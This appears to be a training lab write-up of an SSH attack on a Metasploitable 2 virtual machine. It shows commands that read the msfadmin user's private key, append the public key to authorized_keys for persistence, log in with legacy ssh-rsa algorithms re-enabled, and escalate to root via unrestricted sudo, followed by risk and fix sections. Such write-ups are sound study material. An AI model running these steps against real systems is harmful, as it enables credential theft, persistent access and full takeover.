SSH Attack - Metasploitable 2
Target: 192.168.240.129 - Port 22 / SSH
Lab: Metasploitable 2 - Training Only

What was found
SSH service running old host key algorithms ssh-rsa, ssh-dss.
Modern Kali refuses them by default.
User msfadmin has a private key id_rsa in /home/msfadmin/.ssh/.
authorized_keys had only ssh-dss key, not the ssh-rsa key.
So login with id_rsa was rejected.
User msfadmin has sudo privilege (ALL) ALL.
Proof
1. SSH failed with default settings
Unable to negotiate with 192.168.240.129 port 22: no matching host key type found. Their offer: ssh-rsa,ssh-dss
ssh fail

2. Private key found on target
cat /home/msfadmin/.ssh/id_rsa
cat /home/msfadmin/.ssh/id_rsa.pub
Private key saved locally as keyssh.txt / ssh.hash and permission fixed:

chmod 600 keyssh.txt
chmod

Private key content is not published here.

3. Fix authorized_keys
The RSA public key was not in authorized_keys, so it was added:

cat /home/msfadmin/.ssh/id_rsa.pub >> /home/msfadmin/.ssh/authorized_keys
Files in .ssh:

id_rsa = private key, used to login, permission 600
id_rsa.pub = public key, ssh-rsa ...
authorized_keys = list of allowed public keys
4. Login with old algorithms allowed
ssh -i keyssh.txt -o HostKeyAlgorithms=+ssh-rsa -o PubkeyAcceptedAlgorithms=+ssh-rsa msfadmin@192.168.240.129
ssh login

Post-quantum warning appears because server is old. Ignored in lab.

5. Privilege Escalation via sudo
sudo -l
Result:

User msfadmin may run the following commands on this host:
    (ALL) ALL
sudo -l

Then:

sudo -i
whoami
id
Result:

root
uid=0(root) gid=0(root) groups=0(root)
root

Cron check was also done, no useful entry found in /etc/crontab for this path:

cat /etc/crontab
crontab

Risk
Stolen / leaked SSH private key = full access as msfadmin.
msfadmin with sudo (ALL) ALL = full root access.
Old SSH algorithms ssh-rsa / ssh-dss = weak, should be disabled on real servers.
Private keys must never be shared or pushed to GitHub.


Fix
Remove old host key algorithms, use modern SSH config.
Protect private keys, use passphrase, rotate leaked keys.
Do not give (ALL) ALL sudo to normal users on real systems.
Remove unused keys from authorized_keys.
